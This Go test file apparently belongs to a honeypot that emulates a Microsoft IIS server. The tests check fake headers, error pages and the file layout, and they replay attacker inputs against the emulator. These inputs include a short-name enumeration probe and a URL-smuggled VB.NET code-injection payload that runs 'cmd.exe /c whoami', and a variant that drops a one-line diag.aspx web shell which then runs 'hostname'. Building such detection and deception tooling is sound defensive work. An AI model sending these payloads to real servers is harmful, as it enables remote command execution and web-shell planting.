package iis

import (
	"io/fs"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/vfs"
	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

func TestIISDefaultPagesAndHeaders(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "WIN-TEST"})

	req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	resp := app.Respond(req, nil, nil)
	if resp.Status != http.StatusOK {
		t.Fatalf("GET / status = %d, want 200", resp.Status)
	}
	if got := resp.Header.Get("Server"); got != ServerHeader {
		t.Errorf("Server = %q, want %q", got, ServerHeader)
	}
	if got := resp.Header.Get("X-Powered-By"); got != "ASP.NET" {
		t.Errorf("X-Powered-By = %q, want ASP.NET", got)
	}
	if !strings.Contains(string(resp.Body), "<title>IIS Windows</title>") {
		t.Errorf("body missing IIS title: %q", string(resp.Body))
	}

	req = httptest.NewRequest(http.MethodGet, "/default.aspx", http.NoBody)
	resp = app.Respond(req, nil, nil)
	if got := strings.Join(map[string][]string(resp.Header)["X-AspNet-Version"], ""); got != AspNetVersion {
		t.Errorf("X-AspNet-Version = %q, want %q", got, AspNetVersion)
	}

	req = httptest.NewRequest(http.MethodGet, "/web.config", http.NoBody)
	resp = app.Respond(req, nil, nil)
	if resp.Status != http.StatusNotFound || !strings.Contains(string(resp.Body), "404.8") {
		t.Errorf("GET /web.config => %d %q", resp.Status, string(resp.Body))
	}
	if ct := resp.Header.Get("Content-Type"); ct != "text/html" {
		t.Errorf("errorPage Content-Type = %q, want text/html (matching meta iso-8859-1)", ct)
	}

	// CONNECT proxy probes must be rejected with 405.0, never 200 OK welcome HTML.
	connReq := httptest.NewRequest(http.MethodConnect, "http://mapi.a1net.online:443", http.NoBody)
	connResp := app.Respond(connReq, nil, nil)
	if connResp.Status != http.StatusMethodNotAllowed || !strings.Contains(string(connResp.Body), "405.0") || connResp.Header.Get("Allow") == "" {
		t.Errorf("CONNECT => status=%d allow=%q body=%q", connResp.Status, connResp.Header.Get("Allow"), string(connResp.Body))
	}

	// OPTIONS, 403.14 directory browsing, ~1 shortname enumeration, and .axd stubs.
	opt := app.Respond(httptest.NewRequest(http.MethodOptions, "/", http.NoBody), nil, nil)
	if opt.Status != http.StatusOK || !strings.Contains(opt.Header.Get("Allow"), "OPTIONS") {
		t.Errorf("OPTIONS / => %d %v", opt.Status, opt.Header)
	}
	dirResp := app.Respond(httptest.NewRequest(http.MethodGet, "/uploads/", http.NoBody), nil, nil)
	if dirResp.Status != http.StatusForbidden || !strings.Contains(string(dirResp.Body), "403.14") {
		t.Errorf("GET /uploads/ => %d %q", dirResp.Status, string(dirResp.Body))
	}
	snHit := app.Respond(httptest.NewRequest(http.MethodGet, "/IISSTA~1*/a.aspx", http.NoBody), nil, nil)
	snMiss := app.Respond(httptest.NewRequest(http.MethodGet, "/ZZZZZZ~1*/a.aspx", http.NoBody), nil, nil)
	if snHit.Status != http.StatusNotFound || snMiss.Status != http.StatusBadRequest {
		t.Errorf("shortname enum => hit=%d miss=%d, want 404/400", snHit.Status, snMiss.Status)
	}
	axd := app.Respond(httptest.NewRequest(http.MethodGet, "/WebResource.axd?d=invalid", http.NoBody), nil, nil)
	if axd.Status != http.StatusInternalServerError || !strings.Contains(string(axd.Body), "invalid webresource request") {
		t.Errorf("WebResource.axd => %d %q", axd.Status, string(axd.Body))
	}
}

func TestIISSeedCreatesExpectedLayout(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "WIN-TEST"})
	nodes := map[string]*vfs.Node{}
	app.Seed(nodes, time.Now().UTC())
	for _, want := range []string{
		"/C/inetpub/wwwroot/iisstart.htm",
		"/C/inetpub/wwwroot/web.config",
		"/C/Windows/System32/inetsrv/w3wp.exe",
		"/C/Windows/System32/inetsrv/config/applicationHost.config",
		"/C/Windows/Microsoft.NET/Framework64/v4.0.30319/vbc.exe",
		webapp.VFSPath(DefaultWinSxSWebAdmin + `\default.aspx`),
	} {
		if _, ok := nodes[want]; !ok {
			t.Errorf("Seed missing %s", want)
		}
	}
}

func TestIISNemesIISHeaderAndCommandSimulation(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "WIN-TEST"})

	// 1. Header marker probe (no shell command).
	var recordedMethod, recordedEvidence string
	markerCode := strings.Join([]string{
		`#If P=0`,
		`End Sub`,
		`Shared Sub New`,
		`Dim r=HttpContext.Current.Response`,
		`r.Headers("X-Check")="ok-123"`,
		`r.Write("probe-body")`,
		`r.End`,
		`End Sub`,
		`#Const P=1`,
		`#EndIf`,
	}, "\u2028")
	target := "/(X(A))/:" + url.PathEscape("\u201d,1)\u2028"+markerCode+"'/../../../../Windows/WinSxS/aspnet_webadmin/default.aspx")
	req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	req.RequestURI = target
	req = webapp.WithSubmissionRecorder(req, func(method, _, submitted string) {
		recordedMethod, recordedEvidence = method, submitted
	})

	resp := app.Respond(req, nil, func(method, _, _ string) (string, string) {
		recordedMethod = method
		return "", ""
	})
	if resp.Status != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.Status)
	}
	if got := resp.Header.Get("X-Check"); got != "ok-123" {
		t.Errorf("X-Check = %q, want ok-123", got)
	}
	if string(resp.Body) != "probe-body" {
		t.Errorf("body = %q, want probe-body", string(resp.Body))
	}
	if recordedMethod != nemesiisMethod || !strings.Contains(recordedEvidence, "X-Check=ok-123") {
		t.Errorf("recorded = (%q, %q)", recordedMethod, recordedEvidence)
	}

	// 2. Command execution with output written back to response.
	var ranCmd, ranUser string
	cmdCode := strings.Join([]string{
		`Shared Sub New`,
		`Dim p=New System.Diagnostics.ProcessStartInfo("cmd.exe","/c whoami")`,
		`Dim r=HttpContext.Current.Response`,
		`r.Write(p.StandardOutput.ReadToEnd())`,
		`End Sub`,
	}, "\u2028")
	req = httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	req.RequestURI = "/(X(A))/:" + url.PathEscape("\u201d,1)\u2028"+cmdCode+"'/.../Windows/WinSxS/default.aspx")
	resp = app.Respond(req, nil, func(_, user, cmd string) (string, string) {
		ranUser, ranCmd = user, cmd
		return `iis apppool\defaultapppool` + "\r\n", ""
	})
	if ranUser != DefaultUser || ranCmd != "whoami" {
		t.Errorf("ran = (%q, %q), want (%q, %q)", ranUser, ranCmd, DefaultUser, "whoami")
	}
	if !strings.Contains(string(resp.Body), `iis apppool\defaultapppool`) {
		t.Errorf("response body = %q, want whoami output", string(resp.Body))
	}
}

func TestIISDocRootFileAndFollowUpHandler(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "WIN-TEST"})
	overlay := map[string][]byte{}

	writeCode := strings.Join([]string{
		`Shared Sub New`,
		`System.IO.File.WriteAllText(HttpContext.Current.Server.MapPath("~/diag.aspx"), "Request(""q"")")`,
		`End Sub`,
	}, "\u2028")
	req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	req.RequestURI = "/(X(A))/:" + url.PathEscape("\u201d,1)\u2028"+writeCode+"'/.../Windows/WinSxS/default.aspx")
	req = webapp.WithFileWriter(req, func(_, p string, data []byte, _ fs.FileMode) error {
		overlay[p] = append([]byte(nil), data...)
		return nil
	})
	resp := app.Respond(req, nil, func(_, _, _ string) (string, string) { return "", "" })
	if resp.Status != http.StatusOK {
		t.Fatalf("write status = %d", resp.Status)
	}
	if _, ok := overlay["/C/inetpub/wwwroot/diag.aspx"]; !ok {
		t.Fatalf("expected /C/inetpub/wwwroot/diag.aspx in overlay, got %v", overlay)
	}

	var followCmd string
	req2 := httptest.NewRequest(http.MethodGet, "/diag.aspx?q=hostname", http.NoBody)
	req2 = webapp.WithFileReader(req2, func(_, p string) ([]byte, error) {
		return overlay[p], nil
	})
	resp2 := app.Respond(req2, nil, func(_, _, cmd string) (string, string) {
		followCmd = cmd
		return "WIN-TEST\r\n", ""
	})
	if followCmd != "hostname" || !strings.Contains(string(resp2.Body), "WIN-TEST") {
		t.Errorf("follow-up = (%q, %q)", followCmd, string(resp2.Body))
	}
}
